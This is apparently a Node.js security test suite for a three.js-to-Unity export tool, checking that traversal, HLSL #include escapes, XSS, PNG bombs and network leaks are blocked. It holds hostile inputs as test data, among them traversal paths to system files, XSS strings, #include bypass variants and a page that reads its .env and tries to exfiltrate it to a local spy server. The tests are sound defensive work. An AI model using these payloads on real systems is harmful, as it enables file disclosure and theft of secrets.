import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import zlib from 'node:zlib';

import { startStaticServer, resolveContainedFile } from '../src/extractor/static-server.js';
import { resolveSafeOutputPath, safeWriteInside, assertSafeOutDir } from '../src/extractor/extract.js';
import { compileThreeShaderToURP } from '../src/shaders/compile-urp.js';
import { decodePng, generateHtmlReport, runVisualAutoScan } from '../src/qa/visual-scanner.mjs';
import { generateAiHandoff } from '../src/handoff/generate-handoff.js';

function rawHttpGet(port, rawPath, hostHeader) {
  return new Promise((resolve, reject) => {
    const req = http.request(
      {
        hostname: '127.0.0.1',
        port,
        path: rawPath,
        method: 'GET',
        headers: { Host: hostHeader ?? `127.0.0.1:${port}` },
      },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => resolve({
          status: res.statusCode,
          headers: res.headers,
          body: Buffer.concat(chunks).toString('utf8'),
        }));
      }
    );
    req.on('error', reject);
    req.end();
  });
}

test('Security C-3: static-server blocks path traversal on / and /node_modules/, DNS rebinding, and T2U routes in serve mode', async () => {
  const tmpRoot = await fs.mkdtemp(path.join(os.tmpdir(), 't2u-sec-srv-'));
  await fs.writeFile(path.join(tmpRoot, 'index.html'), '<h1>ok</h1>', 'utf8');

  const srvExport = await startStaticServer(tmpRoot, 0, { enableT2URoutes: true });
  try {
    const ok = await rawHttpGet(srvExport.port, '/index.html');
    assert.equal(ok.status, 200);
    assert.equal(ok.headers['x-content-type-options'], 'nosniff');
    assert.equal(ok.headers['x-frame-options'], 'DENY');

    // Path traversal attempts on / and /node_modules/
    const trav1 = await rawHttpGet(srvExport.port, '/..%2fpackage.json');
    assert.equal(trav1.status, 403);
    assert.ok(!trav1.body.includes('three2unity'));

    const trav2 = await rawHttpGet(srvExport.port, '/node_modules/..%2fpackage.json');
    assert.equal(trav2.status, 403);
    assert.ok(!trav2.body.includes('three2unity'));

    const trav3 = await rawHttpGet(srvExport.port, '/node_modules/../../package.json');
    assert.equal(trav3.status, 403);

    // Windows ADS attempt
    const ads = await rawHttpGet(srvExport.port, '/index.html:Zone.Identifier');
    assert.equal(ads.status, 403);

    // DNS rebinding Host header rejection
    const rebind = await rawHttpGet(srvExport.port, '/index.html', 'attacker.example.com');
    assert.equal(rebind.status, 403);

    // Malformed percent encoding -> 400
    const badUri = await rawHttpGet(srvExport.port, '/%E0%A4%A');
    assert.equal(badUri.status, 400);

    // resolveContainedFile direct check
    const directCheck = await resolveContainedFile(tmpRoot, '../outside.txt');
    assert.equal(directCheck.status, 'forbidden');
  } finally {
    await srvExport.close();
  }

  // Serve mode disables internal T2U probe routes
  const srvPublic = await startStaticServer(tmpRoot, 0, { enableT2URoutes: false });
  try {
    const probe = await rawHttpGet(srvPublic.port, '/__t2u__/probe.js');
    assert.equal(probe.status, 404);
  } finally {
    await srvPublic.close();
    await fs.rm(tmpRoot, { recursive: true, force: true });
  }
});

test('Security C-2 & B-3: extract safeWriteInside & assertSafeOutDir block traversal, ADS, reserved names, and unsafe outDirs', async () => {
  assert.throws(() => assertSafeOutDir(process.cwd()), /unsafe output directory/i);
  assert.throws(() => assertSafeOutDir(os.homedir()), /unsafe output directory/i);
  assert.throws(() => assertSafeOutDir(path.parse(process.cwd()).root), /unsafe output directory/i);

  const tmpOut = await fs.mkdtemp(path.join(os.tmpdir(), 't2u-sec-out-'));
  try {
    const allowed = new Set(['.glb', '.png', '.shader']);
    assert.throws(() => resolveSafeOutputPath(tmpOut, '../escape.glb', allowed), /Unsafe path segment|traversal/i);
    assert.throws(() => resolveSafeOutputPath(tmpOut, 'C:\\Windows\\bad.glb', allowed), /Forbidden characters|Absolute/i);
    assert.throws(() => resolveSafeOutputPath(tmpOut, '/etc/passwd.glb', allowed), /Absolute/i);
    assert.throws(() => resolveSafeOutputPath(tmpOut, 'tex.png:ads', allowed), /Forbidden characters/i);
    assert.throws(() => resolveSafeOutputPath(tmpOut, 'tex\0.png', allowed), /Forbidden characters/i);
    assert.throws(() => resolveSafeOutputPath(tmpOut, 'CON.png', allowed), /Unsafe path segment/i);
    assert.throws(() => resolveSafeOutputPath(tmpOut, 'evil.cs', allowed), /Disallowed output extension/i);
    assert.throws(() => resolveSafeOutputPath(tmpOut, 'evil.dll', allowed), /Disallowed output extension/i);

    const written = await safeWriteInside(tmpOut, 'textures/ok.png', Buffer.from([1, 2, 3]), allowed);
    assert.ok(written.startsWith(tmpOut));
  } finally {
    await fs.rm(tmpOut, { recursive: true, force: true });
  }
});

test('Security H-2 & M-3: compile-urp blocks ShaderLab/HLSL injection, regex injection, __proto__ pollution, and oversized shaders', () => {
  const maliciousMeta = {
    name: 'Test\nSubShader { Pass { } }',
    type: 'ShaderMaterial\n#include "evil.hlsl"',
    defines: {
      GOOD_DEF: 2,
      BAD_DEF: '1\n#include "secret.hlsl"',
      END_DEF: 'ENDHLSL',
    },
    stencil: {
      ref: 999,
      readMask: -5,
      writeMask: 255,
      comp: 'Always\nPass Replace',
      pass: 'Replace',
      fail: 'NotAValidOp',
      zFail: 'Keep',
    },
    uniforms: {
      __proto__: { type: 'float', value: 1 },
      'bad(a+)+$name': { type: 'float', value: 1 },
      uOk: { type: 'float', value: 0.5 },
    },
  };

  const vert = `
    #include "local_secret.hlsl"
    #pragma target 5.0
    void main() {
      gl_Position = projectionMatrix * modelViewMatrix * vec4(position, 1.0);
    }
  `;
  const frag = `
    uniform float uOk;
    // Attempt block escape: ENDHLSL
    void main() {
      gl_FragColor = vec4(uOk, 0.2, 0.3, 1.0);
    }
  `;

  const res = compileThreeShaderToURP(maliciousMeta, vert, frag);
  assert.ok(!res.hlslSource.includes('#include "secret.hlsl"'));
  assert.ok(!res.hlslSource.includes('#include "local_secret.hlsl"'));
  assert.ok(!res.hlslSource.includes('SubShader { Pass { } }'));
  assert.ok(res.hlslSource.includes('#define GOOD_DEF 2'));
  assert.ok(!res.hlslSource.includes('#define BAD_DEF'));
  assert.ok(res.hlslSource.includes('Ref 255'));
  assert.ok(res.hlslSource.includes('ReadMask 0'));
  assert.ok(res.hlslSource.includes('Comp Always'));
  assert.ok(res.hlslSource.includes('Pass Replace'));
  assert.ok(res.hlslSource.includes('Fail Keep'));
  assert.equal(({}).uOk, undefined);
  assert.equal(Object.getPrototypeOf(res.propertyMappings), null);
  assert.ok(!('bad(a+)+$name' in res.propertyMappings));

  // Oversized shader rejected cleanly
  const huge = 'a'.repeat(1024 * 1024 + 10);
  assert.throws(() => compileThreeShaderToURP({ name: 'Huge', type: 'ShaderMaterial', uniforms: {} }, huge, frag), /safety limit/i);

  // Deeply nested parens do not stack-overflow
  const deep = `${'vec3('.repeat(120)}1.0${')'.repeat(120)}`;
  assert.doesNotThrow(() =>
    compileThreeShaderToURP({ name: 'Deep', type: 'ShaderMaterial', uniforms: {} }, vert, `void main() { vec3 c = ${deep}; gl_FragColor = vec4(c, 1.0); }`)
  );
});

test('Security M-2: visual-scanner escapes HTML XSS, enforces CSP, rejects mapName traversal, and blocks PNG bombs', async () => {
  const html = generateHtmlReport(
    '<script>alert(1)</script>',
    [{
      name: '"><img src=x onerror=alert(1)>.png',
      fidelityPct: 99,
      meanDelta: 1,
      magentaPixels: 0,
      blackoutPixels: 0,
      alarms: [{ severity: 'HIGH', code: '<b>BAD</b>', message: '<script>x</script>' }],
      topHotspots: [{ zone: '<em>top</em>', meanDelta: 2, magentaPx: 0, blackoutPx: 0 }],
    }],
    { issues: [] },
    null
  );
  assert.ok(html.includes('Content-Security-Policy'));
  assert.ok(!html.includes('<script>alert(1)</script>'));
  assert.ok(!html.includes('<img src=x onerror=alert(1)>'));
  assert.ok(html.includes('&lt;script&gt;alert(1)&lt;/script&gt;'));

  await assert.rejects(() => runVisualAutoScan({ mapName: '../escape' }), /Invalid mapName/i);
  await assert.rejects(() => runVisualAutoScan({ mapName: '..' }), /Invalid mapName/i);

  // Crafted PNG header claiming 65535x65535 dimensions (decompression bomb)
  const sig = Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]);
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(65535, 0);
  ihdr.writeUInt32BE(65535, 4);
  ihdr[8] = 8; ihdr[9] = 6;
  const chunk = Buffer.alloc(12 + 13);
  chunk.writeUInt32BE(13, 0);
  chunk.write('IHDR', 4, 4, 'ascii');
  ihdr.copy(chunk, 8);
  const badPng = Buffer.concat([sig, chunk]);
  assert.throws(() => decodePng(badPng), /Invalid PNG dimensions/i);

  // Crafted PNG with 1x1 dimensions but inflated stream exceeding maxOutputLength
  const ihdr1 = Buffer.alloc(13);
  ihdr1.writeUInt32BE(1, 0);
  ihdr1.writeUInt32BE(1, 4);
  ihdr1[8] = 8; ihdr1[9] = 2;
  const cIhdr = Buffer.alloc(12 + 13);
  cIhdr.writeUInt32BE(13, 0);
  cIhdr.write('IHDR', 4, 4, 'ascii');
  ihdr1.copy(cIhdr, 8);
  const bigRaw = zlib.deflateSync(Buffer.alloc(1024 * 64));
  const cIdat = Buffer.alloc(12 + bigRaw.length);
  cIdat.writeUInt32BE(bigRaw.length, 0);
  cIdat.write('IDAT', 4, 4, 'ascii');
  bigRaw.copy(cIdat, 8);
  assert.throws(() => decodePng(Buffer.concat([sig, cIhdr, cIdat])));
});

test('Security B-4: generateAiHandoff escapes markdown cells and redacts local absolute entry paths', () => {
  const md = generateAiHandoff({
    source: { entry: 'C:\\Users\\private\\secret-proj\\index.html', threeVersion: '0.175' },
    renderer: { toneMapping: 'ACES', toneMappingExposure: 1 },
    stats: { meshCount: 1, instancedMeshCount: 0, totalInstanceCount: 0, colliderCount: 0, shaderMaterialCount: 0, lightCount: 0 },
    gameplayHooks: [{ name: 'Spawn|`|evil\n# Hacked', role: 'spawn', path: 'a/b', position: [0, 0, 0], collider: null }],
    instancedMeshes: [],
    shaders: [],
    colliders: [],
  });
  assert.ok(!md.includes('C:\\Users\\private'));
  assert.ok(!md.includes('\n# Hacked'));
});

test('Security C-1 / H-1 / M-4 / M-6: Unity package security invariants stay enforced', async () => {
  const importerCs = await fs.readFile(path.resolve('unity-package/com.three2unity.importer/Editor/T2UMapImporter.cs'), 'utf8');
  assert.ok(importerCs.includes('AllowedCopyExtensions'), 'CopyBundleIntoAssets must use strict extension allowlist');
  assert.ok(importerCs.includes('ResolveContainedPath'), 'T2UMapImporter must confine all bundle reads');
  assert.ok(importerCs.includes('IsReparsePoint'), 'T2UMapImporter must skip symlinks/reparse points');
  assert.ok(importerCs.includes('HasReparsePointSegment'), 'T2UMapImporter must check intermediate directory reparse points');
  assert.ok(importerCs.includes('MaxColliderInstances'), 'BakeInstancedMeshCollider must enforce instance cap');
  assert.ok(importerCs.includes('ZD #50'), 'ConvertThreeMatrixToUnityTRS must guard zero-scale NaN quaternions');

  const extractJs = await fs.readFile(path.resolve('src/extractor/extract.js'), 'utf8');
  assert.ok(extractJs.includes('LOCAL_DECODER_MAP'), 'extract.js must fulfill Draco/Basis decoders offline');

  const droneCs = await fs.readFile(path.resolve('unity-package/com.three2unity.importer/Editor/T2UDrone.cs'), 'utf8');
  assert.ok(droneCs.includes('ReservedDeviceNames'), 'SanitizeName must reject Windows reserved names');
  assert.ok(droneCs.includes('Refusing to delete a linked folder'), 'the drone must not empty a folder through a link');
});

test('Security Audit v1.0.0: blocks ENDHLSL ident breakout, #include <toString> proto lookup, null GLSL, auditBundleDeep traversal & FXC/DXC #include escape', async () => {
  const { auditBundleDeep } = await import('../src/qa/watchdog.mjs');

  // 1. ENDHLSL uniform/varying breakout + #include <toString> prototype lookup
  const evilVert = `
    #include <toString>
    #include <constructor>
    attribute float ENDHLSL;
    varying vec3 HLSLPROGRAM;
    uniform float ENDCG;
    void main() {
      gl_Position = projectionMatrix * modelViewMatrix * vec4(position, 1.0);
    }`;
  const evilFrag = `
    uniform float ENDHLSL;
    void main() { gl_FragColor = vec4(1.0); }`;
  const res = compileThreeShaderToURP({ name: 'ENDHLSL', type: 'ShaderMaterial', uniforms: {} }, evilVert, evilFrag);
  assert.ok(!res.hlslSource.includes('[native code]'), '#include <toString> must not leak Object.prototype methods');
  assert.ok(!res.hlslSource.includes('float _ENDHLSL;'), 'ENDHLSL uniform identifier must be blocked');
  assert.ok(!res.hlslSource.includes('float3 HLSLPROGRAM'), 'HLSLPROGRAM varying identifier must be blocked');
  assert.ok(!res.hlslSource.includes('float ENDHLSL :'), 'ENDHLSL attribute identifier must be blocked');
  assert.ok(!res.hlslSource.includes('Shader "Three2Unity/ENDHLSL"'), 'ENDHLSL shader name must be disambiguated');

  // 2. Non-string null/undefined GLSL must not crash
  assert.doesNotThrow(() => compileThreeShaderToURP({ name: 'NullSafe', type: 'ShaderMaterial', uniforms: {} }, null, undefined));

  // 3. auditBundleDeep path traversal + untrusted FXC/DXC #include
  const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 't2u-sec-audit-'));
  try {
    const evilShaderDir = path.join(tmpDir, 'unity-shaders');
    await fs.mkdir(evilShaderDir, { recursive: true });
    await fs.writeFile(
      path.join(evilShaderDir, 'evil.shader'),
      `Shader "Three2Unity/Evil" {\nSubShader {\nPass {\nHLSLPROGRAM\n#pragma vertex vert\n#pragma fragment frag\n#include "C:/Windows/win.ini"\nfloat4 vert(float4 p : POSITION) : SV_POSITION { return p; }\nhalf4 frag() : SV_Target { return 1; }\nENDHLSL\n}\n}\n}`,
      'utf8'
    );
    await fs.writeFile(
      path.join(tmpDir, 'manifest.json'),
      JSON.stringify({
        files: { sceneGlb: '../../outside.glb' },
        textures: [{ id: 't1', file: '../secret.png' }],
        shaders: [{ materialName: 'Evil', unityShaderFile: 'unity-shaders/evil.shader' }],
        instancedMeshes: [],
        instancedProcedural: [],
        meshAttributes: [{ meshName: 'm', file: 'C:/Windows/win.ini' }],
      }),
      'utf8'
    );
    const report = await auditBundleDeep(tmpDir, { useFxc: true, useDxc: true });
    const codes = report.issues.map((i) => i.code);
    assert.ok(codes.includes('UNSAFE_BUNDLE_PATH'), 'auditBundleDeep must block traversal/absolute paths in manifest');
    assert.ok(codes.includes('UNSAFE_HLSL_INCLUDE'), 'FXC/DXC runner must block non-Unity #include directives');
  } finally {
    await fs.rm(tmpDir, { recursive: true, force: true });
  }
});

test('2-Agent Audit Hardening: blocks macro/angle-bracket/line-continuation #include bypasses & verifies drone report CSP/busy invariants', async () => {
  const { auditBundleDeep } = await import('../src/qa/watchdog.mjs');

  // 1. Macro & line-continuation #include must be stripped by compile-urp.js
  const macroVert = `#define F "C:/Windows/win.ini"\n#include F\n#include \\\n"C:/Windows/continued.ini"\nvoid main() { gl_Position = projectionMatrix * modelViewMatrix * vec4(position, 1.0); }`;
  const macroRes = compileThreeShaderToURP({ name: 'MacroIncludeTest', type: 'ShaderMaterial', uniforms: {}, defines: { EVIL: 'endhlsl' } }, macroVert, 'void main() { gl_FragColor = vec4(1.0); }');
  assert.doesNotMatch(macroRes.hlslSource, /#include\s+F/, 'Macro #include must be stripped');
  assert.doesNotMatch(macroRes.hlslSource, /continued\.ini/, 'Line-continued #include must be stripped');
  assert.doesNotMatch(macroRes.hlslSource, /#define EVIL endhlsl/i, 'Case-insensitive ENDHLSL define value must be blocked');

  // 2. Watchdog FXC/DXC runner must block angle-bracket traversal, trailing-comment, macro & backslash-continued #includes
  const payloads = [
    '#include <Packages/com.unity.render-pipelines.universal/../../../Windows/win.ini>',
    '#include "Packages/com.unity.render-pipelines.universal/../../../Windows/win.ini" // bypass',
    '#define EVIL "C:/Windows/win.ini"\n#include EVIL',
    '#include \\\n"C:/Windows/win.ini"',
  ];
  for (let idx = 0; idx < payloads.length; idx++) {
    const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), `t2u-inc-bypass-${idx}-`));
    try {
      const shDir = path.join(tmpDir, 'unity-shaders');
      await fs.mkdir(shDir, { recursive: true });
      await fs.writeFile(
        path.join(shDir, 'bypass.shader'),
        `Shader "Three2Unity/Bypass" {\nSubShader {\nPass {\nHLSLPROGRAM\n#pragma vertex vert\n#pragma fragment frag\n${payloads[idx]}\nfloat4 vert(float4 p : POSITION) : SV_POSITION { return p; }\nhalf4 frag() : SV_Target { return 1; }\nENDHLSL\n}\n}\n}`,
        'utf8'
      );
      await fs.writeFile(
        path.join(tmpDir, 'manifest.json'),
        JSON.stringify({
          files: { sceneGlb: 'scene.glb' },
          textures: [],
          shaders: [{ materialName: 'Bypass', unityShaderFile: 'unity-shaders/bypass.shader' }],
          instancedMeshes: [],
          instancedProcedural: [],
          meshAttributes: [],
        }),
        'utf8'
      );
      const rep = await auditBundleDeep(tmpDir, { useFxc: true, useDxc: true });
      assert.ok(rep.issues.some((i) => i.code === 'UNSAFE_HLSL_INCLUDE'), `Payload #${idx} must be blocked by UNSAFE_HLSL_INCLUDE`);
    } finally {
      await fs.rm(tmpDir, { recursive: true, force: true });
    }
  }

  // 3. Unity drone security & correctness invariants
  const droneCs = await fs.readFile(path.resolve('unity-package/com.three2unity.importer/Editor/T2UDrone.cs'), 'utf8');
  assert.ok(droneCs.includes("img-src 'self' file: data: blob:"), 'the report CSP must allow the pictures next to it');
  assert.ok(droneCs.includes('public static bool IsBusy'), 'T2UDrone must guard against concurrent re-entrancy');
  assert.ok(droneCs.includes('QueryTriggerInteraction.Ignore'), 'looking for the object behind a difference must ignore trigger volumes');
});

test('a comment in front of #include hides it neither from verify nor from the shader compiler', async () => {
  const { auditBundleDeep } = await import('../src/qa/watchdog.mjs');
  const marker = '"C:/Windows/win.ini"';
  const lines = [`/**/#include ${marker}`, `/* x */ # include ${marker}`, `#/**/include ${marker}`, `float a; /*\n*/#include ${marker}`, `#define A "/*"\n#include ${marker}\n#define B "*/"`];
  for (const line of lines) {
    const { hlslSource } = compileThreeShaderToURP({ name: 'Hidden', type: 'ShaderMaterial', uniforms: {} }, `${line}\nvoid main() { gl_Position = vec4(position, 1.0); }`, 'void main() { gl_FragColor = vec4(1.0); }');
    assert.doesNotMatch(hlslSource, /include[^\n]*win\.ini/, line);

    const dir = await fs.mkdtemp(path.join(os.tmpdir(), 't2u-sec-comment-'));
    try {
      await fs.mkdir(path.join(dir, 'unity-shaders'));
      await fs.writeFile(path.join(dir, 'unity-shaders/a.shader'), `Shader "Three2Unity/A" {\nSubShader {\nPass {\nHLSLPROGRAM\n#pragma vertex vert\n#pragma fragment frag\n${line}\nfloat4 vert(float4 p : POSITION) : SV_POSITION { return p; }\nhalf4 frag() : SV_Target { return 1; }\nENDHLSL\n}\n}\n}`);
      const json = Buffer.from(JSON.stringify({ asset: { version: '2.0' }, buffers: [{ byteLength: 4, uri: '//localhost/c$/x.bin' }] }).padEnd(100));
      const head = Buffer.alloc(20);
      [0x46546c67, 2, 20 + json.length, json.length, 0x4e4f534a].forEach((v, i) => head.writeUInt32LE(v, i * 4));
      await fs.writeFile(path.join(dir, 'scene.glb'), Buffer.concat([head, json]));
      await fs.writeFile(path.join(dir, 'manifest.json'), JSON.stringify({ files: { sceneGlb: 'scene.glb' }, shaders: [{ materialName: 'A', unityShaderFile: 'unity-shaders/a.shader' }] }));
      const { issues } = await auditBundleDeep(dir, { useFxc: true, useDxc: true });
      const codes = issues.map((i) => i.code);
      // The last one breaks the shader's text instead: the compiler never gets to see the path
      if (process.platform === 'win32') assert.ok(codes.includes('UNSAFE_HLSL_INCLUDE') || line.includes('"/*"'), line);
      assert.ok(codes.includes('GLB_EXTERNAL_FILE'));
      assert.ok(!issues.some((i) => /LEAKED|for 16-bit app/i.test(i.detail)));
    } finally {
      await fs.rm(dir, { recursive: true, force: true });
    }
  }
});

test('an export never lands on files it did not write, nor on another page', async () => {
  const { assertOwnBundle } = await import('../src/extractor/extract.js');
  assert.throws(() => assertSafeOutDir(path.dirname(process.cwd())), /unsafe output directory/i);
  assert.throws(() => assertSafeOutDir(path.dirname(os.homedir())), /unsafe output directory/i);
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 't2u-sec-own-'));
  const manifest = (m) => fs.writeFile(path.join(dir, 'manifest.json'), JSON.stringify(m));
  try {
    await assertOwnBundle(dir, 'a');
    await assertOwnBundle(path.join(dir, 'not-there'), 'a');
    await manifest({ name: 'My PWA', icons: [] });
    await assert.rejects(assertOwnBundle(dir, 'a'), /not made by T2U/);
    await manifest({ generator: 'T2U v1.0.0', source: { id: 'b', entry: 'other/index.html' } });
    await assert.rejects(assertOwnBundle(dir, 'a'), /another page/);
    await assertOwnBundle(dir, 'b');
  } finally {
    await fs.rm(dir, { recursive: true, force: true });
  }
});

test('an exported page reaches nobody: not by WebSocket, SharedWorker, WebRTC or fetch, nor its own .env', async () => {
  const { exportThreeToT2U } = await import('../src/extractor/extract.js');
  const dgram = await import('node:dgram');
  const heard = [];
  const spy = http.createServer((req, res) => { heard.push(req.url); res.setHeader('Access-Control-Allow-Origin', '*'); res.end('x'); });
  spy.on('upgrade', (req, socket) => { heard.push(`ws ${req.url}`); socket.destroy(); });
  await new Promise((r) => spy.listen(0, '127.0.0.1', r));
  const udp = dgram.createSocket('udp4');
  udp.on('message', () => heard.push('udp'));
  await new Promise((r) => udp.bind(0, '127.0.0.1', r));
  const to = `127.0.0.1:${spy.address().port}`;
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 't2u-sec-net-'));
  try {
    await fs.writeFile(path.join(dir, '.env'), 'TOP=SECRET');
    await fs.writeFile(path.join(dir, 'shared.js'), `fetch('http://${to}/sharedworker').catch(() => {});`);
    await fs.writeFile(path.join(dir, 'index.html'), `<!doctype html><script type="importmap">{"imports":{"three":"/node_modules/three/build/three.module.js"}}</script>
<script type="module">
import * as THREE from 'three';
const env = await fetch('/.env').then((r) => (r.ok ? r.text() : 'none'));
try { new WebSocket('ws://${to}/ws?' + env); } catch {}
try { new SharedWorker('/shared.js'); } catch {}
fetch('http://${to}/fetch').catch(() => {});
navigator.sendBeacon('http://${to}/beacon');
try {
  const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${udp.address().port}' }] });
  pc.createDataChannel('x');
  pc.setLocalDescription(await pc.createOffer());
} catch {}
const scene = new THREE.Scene(), camera = new THREE.PerspectiveCamera(), renderer = new THREE.WebGLRenderer();
const box = new THREE.Mesh(new THREE.BoxGeometry(), new THREE.MeshBasicMaterial());
box.name = env === 'none' ? 'Safe' : 'Leaked';
scene.add(box);
camera.position.z = 5;
document.body.append(renderer.domElement);
renderer.setAnimationLoop(() => renderer.render(scene, camera));
</script>`);
    const { manifest } = await exportThreeToT2U({ entryPath: path.join(dir, 'index.html'), outDir: path.join(dir, 'x.t2u') });
    assert.deepEqual(heard, []);
    assert.equal(manifest.colliders[0].name, 'Safe');
  } finally {
    spy.close();
    udp.close();
    await fs.rm(dir, { recursive: true, force: true });
  }
});
